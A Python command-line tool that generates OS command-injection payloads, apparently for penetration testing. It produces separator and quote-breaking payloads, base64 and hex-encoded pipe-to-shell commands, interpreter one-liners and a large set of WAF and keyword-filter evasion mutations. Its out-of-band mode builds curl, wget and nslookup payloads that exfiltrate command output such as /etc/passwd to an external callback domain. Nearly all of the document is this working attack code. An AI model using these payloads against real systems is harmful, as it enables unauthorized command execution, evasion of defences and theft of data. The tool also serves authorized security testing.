#!/usr/bin/env python3
"""
Command injection payload variation generator.

Takes a base command (e.g. "id" or "cat /etc/passwd") and produces the
common injection-context variations used when testing for OS command
injection. Intended for use against targets you are authorized to test.

Usage:
    python3 gen_payloads.py "id"
    python3 gen_payloads.py "cat /etc/passwd" -o payloads.txt
"""

import argparse
import base64
import re
import sys

PLACEHOLDER = "{{CMD}}"

# Templates use {{CMD}} as the substitution point for the base command.                                                               # Where a payload needs the command split into pieces (e.g. path-split
# tricks, base64 wrapping), we build those separately below.
TEMPLATES = [
    ";{{CMD}}",
    ";{{CMD}};",
    ";{{CMD}}#",
    ";{{CMD}} &",
    ";{{CMD}}|",
    ";{{CMD}} //",
    ";{{CMD}} ;#",
    ";{{CMD}}${IFS}#",
    ";{{CMD}}%00",
    ";{{CMD}}\\x00",
    "&&{{CMD}}",
    "&{{CMD}}",
    "|{{CMD}}",
    "||{{CMD}}",
    "`{{CMD}}`",
    "$({{CMD}})",
    "%0a {{CMD}}",
    "%0d%0a {{CMD}}",
    "%0a%0d{{CMD}}",
    ";{{CMD}}${IFS}",
    ";${IFS}{{CMD}}",
    "$IFS$9{{CMD}}",
    "%3B{{CMD}}",
    "%26%26{{CMD}}",
    "%7C{{CMD}}",
    "%60{{CMD}}%60",
    "%24%28{{CMD}}%29",
    "%253B{{CMD}}",
    "%2526%2526{{CMD}}",
    ";{{CMD}}/**/",
    ";/**/{{CMD}}",
    "$(`{{CMD}}`)",
    "$(${IFS}{{CMD}})",
    "$({{CMD}}${IFS})",
    "`$({{CMD}})`",
]

# Templates that need the *binary path* rather than the full command
# (so they only make sense for single-word commands like "id").
PATH_TEMPLATES = [
    "|{path}",
    ";{path}",
    "$({path})",
    "`{path}`",
]

# Interpreter one-liners, keyed by language, with {cmd} substituted in.
INTERPRETERS = [
    ("perl",   ';perl -e \'exec "{cmd}"\''),
    ("python", ";python -c \"import os;os.system('{cmd}')\""),
    ("python3",";python3 -c \"__import__('os').system('{cmd}')\""),
    ("ruby",   ';ruby -e \'system("{cmd}")\''),
    ("php",    ";php -r 'system(\"{cmd}\");'"),
    ("node",   ';node -e \'require("child_process").exec("{cmd}",(e,o)=>console.log(o))\''),
    ("awk",    ';awk \'BEGIN{{system("{cmd}")}}\''),
    ("lua",    ';lua -e \'os.execute("{cmd}")\''),
]


def quote_variants(cmd: str):
    """Variants that wrap the command in quote-breaking context."""
    return [
        f"' ;{cmd}; '",
        f'" ;{cmd}; "',
        f"'||{cmd}||'",
        f'"||{cmd}||"',
        f"')||{cmd}||('",
        f'")||{cmd}||("',
    ]


def char_split_variants(cmd: str):
    """
    Variants that split the command into characters/words to dodge naive
    keyword filters. These are built from the FIRST WORD of the command
    only (e.g. "id" from "id" or "cat" from "cat /etc/passwd"), since
    that's how these bypass techniques are normally demonstrated.
    """
    first_word = cmd.split()[0] if cmd.split() else cmd
    rest = cmd[len(first_word):]  # keep any trailing args, e.g. " /etc/passwd"

    variants = []

    if len(first_word) == 2:
        a, b = first_word[0], first_word[1]
        variants += [
            f";{a}''{b}{rest}",
            f';{a}""{b}{rest}',
            f";{a}\\{b}{rest}",
            f";{a}$@{b}{rest}",
            f";{a}$(){b}{rest}",
            f";'{a}''{b}'{rest}",
            f';"{a}""{b}"{rest}',
            f";{a}\\\n{b}{rest}",
        ]

    variants += [
        f";a={first_word[0]};b={first_word[1:]};$a$b{rest}" if len(first_word) > 1 else "",
    ]
    variants = [v for v in variants if v]

    return variants


def path_variants(cmd: str):
    """
    Variants that reference the command via common absolute paths and
    path-globbing tricks. Only meaningful for single-word commands.
    """
    first_word = cmd.split()[0] if cmd.split() else cmd
    rest = cmd[len(first_word):]
    out = []

    paths = [
        f"/usr/bin/{first_word}",
        f"/bin/{first_word}",
    ]
    for p in paths:
        out.append(f"|{p}{rest}")
        out.append(f";{p}{rest}")
        out.append(f"$({p}{rest})")
        out.append(f"`{p}{rest}`")

    out.append(f";/bin/busybox {first_word}{rest}")
    out.append(f";/???/{first_word}{rest}")
    out.append(f";/usr/???/{first_word}{rest}")
    # letter-wildcard version of /usr/bin, approximated generically
    out.append(f";/u?r/bin/{first_word}{rest}")
    out.append(f';;{PLACEHOLDER_IGNORE}' if False else f";${{PATH:0:1}}usr${{PATH:0:1}}bin${{PATH:0:1}}{first_word}{rest}")
    out.append(f";x=/usr/bin/{first_word};$x{rest}")
    out.append(f";$(which {first_word}){rest}")

    return out


def wrapper_variants(cmd: str):
    """printf / env / exec / command / xargs / find wrappers."""
    return [
        f";$(printf '{cmd}')",
        f";env {cmd}",
        f";exec {cmd}",
        f";command {cmd}",
        ";xargs -0 {cmd} </dev/null".format(cmd=cmd),
        f";find / -maxdepth 0 -exec {cmd} \\;",
    ]


def base64_variants(cmd: str):
    b64 = base64.b64encode(cmd.encode()).decode()
    return [
        f";echo {b64} | base64 -d | bash",
        f";echo {b64} | base64 -d | sh",
        f"`echo {b64}|base64 -d|sh`",
        f"$(echo {b64}|base64 -d|sh)",
        f";bash -c $(echo {b64}|base64 -d)",
    ]


def interpreter_variants(cmd: str):
    return [tmpl.format(cmd=cmd) for _, tmpl in INTERPRETERS]


# ---------------------------------------------------------------------------
# Filter / WAF bypass transforms
#
# These don't add new injection *contexts* — they take a command (or a
# whole payload) and mutate it so that naive keyword/regex filters (blocking
# "cat", "/bin/", a literal space, etc.) are less likely to match, while the
# shell still parses it correctly. Combine with the context payloads above.
# ---------------------------------------------------------------------------

def whitespace_variants(cmd: str):
    """
    Replace the space(s) in `cmd` with alternative whitespace-equivalent
    sequences, to dodge filters that block the literal space character or
    look for 'command arg' as a substring.
    """
    if " " not in cmd:
        return []
    # NOTE: %09/%20/+ only decode to real whitespace once a URL/form decoder
    # runs on the input (e.g. a web app param) — they will NOT work if
    # pasted directly into a raw shell, by design.
    subs = ["${IFS}", "$IFS$9", "\t", "%09", "%20", "+"]
    out = []
    for sub in subs:
        out.append(cmd.replace(" ", sub))
    # Brace-expansion form: {cat,/etc/passwd} needs no space at all in bash
    parts = cmd.split()
    if len(parts) >= 2:
        out.append("{" + ",".join(parts) + "}")
    return [f";{v}" for v in out]


def hex_encoded_variants(cmd: str):
    """
    Encode the command as \\xHH escapes (works with $'...' ANSI-C quoting
    in bash/zsh) or as a $'...' string, so the literal command text never
    appears in the payload.
    """
    hex_escaped = "".join(f"\\x{ord(c):02x}" for c in cmd)
    out = [
        f";eval $'{hex_escaped}'",
        f";bash -c $'{hex_escaped}'",
    ]
    # The bare form (no eval/bash -c) only actually executes when the
    # command is a single word with no embedded spaces — with a space,
    # $'...' is one quoted token and the shell looks for a binary whose
    # NAME contains that space, which fails. Only emit it when safe.
    if " " not in cmd:
        out.append(f";$'{hex_escaped}'")
    return out


def double_url_encoded_variants(cmd: str):
    """Double URL-encode separators + command, for filters that decode once."""
    import urllib.parse
    once = urllib.parse.quote(cmd)
    twice = urllib.parse.quote(once)
    return [
        f"%3B{twice}",
        f"%253B{once}",
    ]


def concatenation_variants(cmd: str):
    """
    Build the command via shell string concatenation / variable
    reassembly so no single filtered keyword appears intact.
    Works best for single-word commands.
    """
    first_word = cmd.split()[0] if cmd.split() else cmd
    rest = cmd[len(first_word):]
    out = []

    if len(first_word) >= 2:
        mid = len(first_word) // 2
        a, b = first_word[:mid], first_word[mid:]
        out += [
            f";{a}$(echo -n){b}{rest}",             # empty $() splits token
            f";{a}''{b}{rest}",
            f';{a}""{b}{rest}',
            f";{a}\\{b}{rest}",                        # backslash splits token
            f";$({{ echo {a}{b}; }}){rest}",
        ]
        out.append(f";printf -v _c '%s%s' '{a}' '{b}'; $_c{rest}")

    # Reverse + rev trick
    out.append(f";$(rev<<<'{first_word[::-1]}'){rest}")

    return out


def comment_insertion_variants(cmd: str):
    """
    Insert empty-expansion no-ops between tokens. Bash expands $() / "" /
    '' to nothing, which can split a blocked keyword without changing what
    actually runs.

    NOTE: a literal trailing "${IFS}#comment" does NOT work as a shell
    comment — '#' only starts a comment when it is the first character of
    a token as the parser reads it from the source, not after a variable
    expansion creates a new word at runtime (verified: it ends up as a
    literal argument instead). That broken variant has been left out.
    """
    parts = cmd.split(" ", 1)
    base = parts[0]
    rest = f" {parts[1]}" if len(parts) > 1 else ""
    out = []
    if len(base) > 1:
        mid = len(base) // 2
        out.append(f";{base[:mid]}$(){base[mid:]}{rest}")
        out.append(f";{base[:mid]}\"\"{base[mid:]}{rest}")
    return out


def case_variants(cmd: str):
    """
    Mixed/alternating case. Irrelevant to case-sensitive shells (Linux),
    but useful when the target ultimately runs on Windows cmd.exe (which
    is case-insensitive) or when the filter itself is case-sensitive
    while the backend normalizes case before executing.
    """
    alt = "".join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(cmd))
    return [f";{alt}", f";{cmd.upper()}", f";{cmd.swapcase()}"]


def _wildcard_token(word: str) -> str:
    """Replace a token's interior characters with '?' globs, keeping length."""
    if len(word) <= 2:
        return word
    return word[0] + "?" * (len(word) - 2) + word[-1]


def glob_wildcard_variants(cmd: str):
    """
    Replace characters in the command's PATH ARGUMENTS and binary DIRECTORY
    with shell glob wildcards (?, *) that the shell expands against real
    filenames before execution — so the literal blocked string (e.g.
    "/etc/passwd") never appears in the payload at all.

    Deliberately does NOT wildcard the binary/command NAME itself (e.g.
    turning "cat" into "c?t"): on a real filesystem short command names
    collide constantly (c?t matches both /usr/bin/cat and /usr/bin/cut;
    c*t matches a dozen+ binaries), and an ambiguous glob at the command
    position expands into multiple words, silently running the wrong
    thing. Full absolute paths with a multi-char wildcarded middle are
    long enough to be unique in practice, so those are safe to use.
    """
    first_word = cmd.split()[0] if cmd.split() else cmd
    rest = cmd[len(first_word):]
    out = []

    # Wildcard only the DIRECTORY, keep the real binary name exact and
    # unambiguous.
    out.append(f";/???/{first_word}{rest}")      # matches /bin/<cmd>
    out.append(f";/????/{first_word}{rest}")     # matches /sbin/<cmd> (if present there)
    out.append(f";/usr/???/{first_word}{rest}")  # matches /usr/bin/<cmd>

    # Wildcard the path ARGUMENT (e.g. /etc/passwd -> /e??/pa??wd). Each
    # path component is long enough once wildcarded that it's effectively
    # unique, unlike a 2-4 char command name.
    if rest.strip():
        def mangle(m):
            return _wildcard_token(m.group(0))
        wild_rest = re.sub(r"[A-Za-z0-9_]+", mangle, rest)
        out.append(f";{first_word}{wild_rest}")

    return out


def full_split_variants(cmd: str):
    """
    Split the first word at EVERY character boundary (not just the
    midpoint) using empty-expanding separators, so a keyword filter never
    sees the full token intact even as a substring.
    """
    first_word = cmd.split()[0] if cmd.split() else cmd
    rest = cmd[len(first_word):]
    chars = list(first_word)
    if len(chars) < 2:
        return []
    return [
        f";{''.join(c + chr(39)*2 for c in chars[:-1]) + chars[-1]}{rest}",   # a''b''c
        f';{"".join(c + chr(34)*2 for c in chars[:-1]) + chars[-1]}{rest}',    # a""b""c
        f";{'$()'.join(chars)}{rest}",                                        # a$()b$()c
        f";{chr(92).join(chars)}{rest}",                                      # a\b\c
    ]


def empty_token_insertion_variants(cmd: str):
    """
    Insert a token that expands to nothing (unset $@ / $* / an unset var)
    in the middle of the command word — e.g. who$@ami -> whoami. Looks
    like a different, unfiltered word until the shell expands it.
    """
    first_word = cmd.split()[0] if cmd.split() else cmd
    rest = cmd[len(first_word):]
    n = len(first_word)
    if n < 2:
        return []
    out = []
    tokens = ["$@", "$*", "${unset_var}", "$9"]
    for tok in tokens:
        mid = n // 2
        out.append(f";{first_word[:mid]}{tok}{first_word[mid:]}{rest}")
    return out


def reverse_pipe_variant(cmd: str):
    """Reverse the whole command string and have the shell reverse it back and run it."""
    reversed_cmd = cmd[::-1]
    return [
        f';echo "{reversed_cmd}" | rev | bash',
        f"`echo '{reversed_cmd}'|rev`",
        f"$(echo '{reversed_cmd}'|rev)",
    ]


def var_substring_strip_variants(cmd: str):
    """
    Hide the command inside a variable by splicing in junk filler text at
    one or more points, then reconstruct it at run time with bash's
    ${var//filler/} global substring removal before eval'ing it. The
    filler never matches anything a keyword filter is looking for, and
    the sensitive string is never contiguous in the payload either.
    """
    n = len(cmd)
    if n < 2:
        return []
    fillers = ["XqZ9", "zzZQ1"]
    out = []
    for filler in fillers:
        mid = n // 2
        mangled = cmd[:mid] + filler + cmd[mid:]
        out.append(f";x='{mangled}';eval \"${{x//{filler}/}}\"")

        t1, t2 = n // 3, (2 * n) // 3
        mangled2 = cmd[:t1] + filler + cmd[t1:t2] + filler + cmd[t2:]
        out.append(f";x='{mangled2}';eval \"${{x//{filler}/}}\"")
    return out


def build_bypass_variants(cmd: str):
    """All filter-evasion mutations, separate from the context payloads."""
    out = []
    out += whitespace_variants(cmd)
    out += hex_encoded_variants(cmd)
    out += double_url_encoded_variants(cmd)
    out += concatenation_variants(cmd)
    out += comment_insertion_variants(cmd)
    out += case_variants(cmd)
    out += glob_wildcard_variants(cmd)
    out += full_split_variants(cmd)
    out += empty_token_insertion_variants(cmd)
    out += reverse_pipe_variant(cmd)
    out += var_substring_strip_variants(cmd)

    # dedupe
    seen = set()
    deduped = []
    for p in out:
        if p not in seen:
            seen.add(p)
            deduped.append(p)
    return deduped


# ---------------------------------------------------------------------------
# Out-of-band (OOB) payloads
#
# For header injection (and any sink with no reflected output), timing and
# response-body checks are unreliable. A DNS or HTTP callback to a domain
# you control (Burp Collaborator, interactsh, etc.) is the clearest signal:
# a hit proves execution regardless of what the response looks like.
# ---------------------------------------------------------------------------

def _dns_safe_exfil_expr(exfil_cmd: str) -> str:
    """
    Build a shell expression that base64-encodes a command's output into a
    DNS-label-safe string: no '=' padding, no '+'/'/' (not valid in a DNS
    label), newlines stripped, and truncated to 63 chars (the max length
    of a single DNS label) so it doesn't get silently truncated/mangled
    by a resolver.
    """
    return (
        f"$({exfil_cmd} 2>&1 | base64 | tr -d '=\\n' | tr '+/' '-_' | head -c 63)"
    )


def build_oob_variants(domain: str, exfil_cmd: str = "id"):
    """
    Generate OOB payloads against `domain` (your Collaborator/interactsh
    domain). Two kinds:
      - Plain reachability checks (nslookup/dig/curl/wget/ping) — proves
        the injection point can make the backend talk to the network at
        all, with no encoding needed.
      - Data-exfil checks — runs `exfil_cmd` (default "id"), base64-encodes
        the output DNS-label-safely, and leaks it as a subdomain, so a
        single Collaborator hit also gives you the command's output.
    Each is wrapped in a handful of the separators most likely to work in
    a header context, plus an ${IFS} variant for filters that block
    literal spaces.
    """
    enc = _dns_safe_exfil_expr(exfil_cmd)

    oob_commands = [
        f"nslookup {domain}",
        f"dig {domain} +short",
        f"curl -s http://{domain}/",
        f"wget -q http://{domain}/ -O /dev/null",
        f"ping -c 1 {domain}",
        f"nslookup {enc}.{domain}",
        f"curl -s http://{enc}.{domain}/",
    ]

    wrappers = [
        ";{c}",
        ";{c};",
        "|{c}",
        "||{c}",
        "&&{c}",
        "`{c}`",
        "$({c})",
        "%0a{c}",
        "' ;{c}; '",
        '" ;{c}; "',
    ]

    out = []
    for oc in oob_commands:
        for w in wrappers:
            out.append(w.replace("{c}", oc))
        # ${IFS} variant, for filters that strip literal spaces (common on
        # header values, which are more likely to be regex-filtered than
        # shell-escaped)
        ifs_oc = oc.replace(" ", "${IFS}")
        out.append(f";{ifs_oc}")
        out.append(f"`{ifs_oc}`")

    seen = set()
    deduped = []
    for p in out:
        if p not in seen:
            seen.add(p)
            deduped.append(p)
    return deduped


def build_payloads(cmd: str):
    payloads = []

    # Core templates (direct substitution)
    for t in TEMPLATES:
        payloads.append(t.replace(PLACEHOLDER, cmd))

    # Quote-context variants
    payloads += quote_variants(cmd)

    # URL-encoded newline / semicolon / percent-based ones already in TEMPLATES

    # Character-splitting bypass variants (first word only)
    payloads += char_split_variants(cmd)

    # Path-based variants
    payloads += path_variants(cmd)

    # printf/env/exec/command/xargs/find wrappers
    payloads += wrapper_variants(cmd)

    # Base64-encoded pipe-to-shell variants
    payloads += base64_variants(cmd)

    # Interpreter one-liners
    payloads += interpreter_variants(cmd)

    # dedupe while preserving order
    seen = set()
    out = []
    for p in payloads:
        if p not in seen:
            seen.add(p)
            out.append(p)
    return out


EXAMPLES = """\
examples:
  # all injection-context payloads for a command
  gen_payloads.py "id"
  gen_payloads.py "cat /etc/passwd" -o payloads.txt

  # + filter/WAF-evasion mutations (encoding, splitting, glob, etc.)
  gen_payloads.py "id" --bypass

  # ONLY the filter-evasion mutations, skip context payloads
  gen_payloads.py "id" --bypass-only

  # plain reachability check (no data exfil)
  gen_payloads.py --oob your-id.oastify.com

  # exfiltrate `id` output via DNS subdomain (default)
  gen_payloads.py --oob your-id.oastify.com -o headers_payloads.txt

  # exfiltrate a different command's output
  gen_payloads.py --oob your-id.oastify.com --oob-cmd "cat /etc/passwd"
"""


def main():
    parser = argparse.ArgumentParser(
        description="Generate OS command-injection payload variations.",
        epilog=EXAMPLES,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument(
        "command", nargs="?", default=None,
        help="base command, e.g. 'id' or 'cat /etc/passwd' (not needed with --oob)"
    )
    parser.add_argument("-o", "--output", help="write to file instead of stdout")
    parser.add_argument(
        "--bypass", action="store_true",
        help="also include filter/WAF-evasion mutations"
    )
    parser.add_argument(
        "--bypass-only", action="store_true",
        help="only the filter-evasion mutations, skip context payloads"
    )
    parser.add_argument(
        "--oob", metavar="DOMAIN",
        help="generate OOB DNS/HTTP payloads for this Collaborator/interactsh domain"
    )
    parser.add_argument(
        "--oob-cmd", default="id", metavar="CMD",
        help="command to exfiltrate via --oob (default: id)"
    )
    args = parser.parse_args()

    if args.oob:
        payloads = build_oob_variants(args.oob, args.oob_cmd)
    elif args.bypass_only:
        if args.command is None:
            parser.error("a command is required unless --oob is used")
        payloads = build_bypass_variants(args.command)
    else:
        if args.command is None:
            parser.error("a command is required unless --oob is used")
        payloads = build_payloads(args.command)
        if args.bypass:
            payloads += build_bypass_variants(args.command)
            seen = set()
            deduped = []
            for p in payloads:
                if p not in seen:
                    seen.add(p)
                    deduped.append(p)
            payloads = deduped

    if args.output:
        with open(args.output, "w") as f:
            f.write("\n".join(payloads) + "\n")
        print(f"Wrote {len(payloads)} payloads to {args.output}", file=sys.stderr)
    else:
        for p in payloads:
            print(p)


if __name__ == "__main__":
    main()
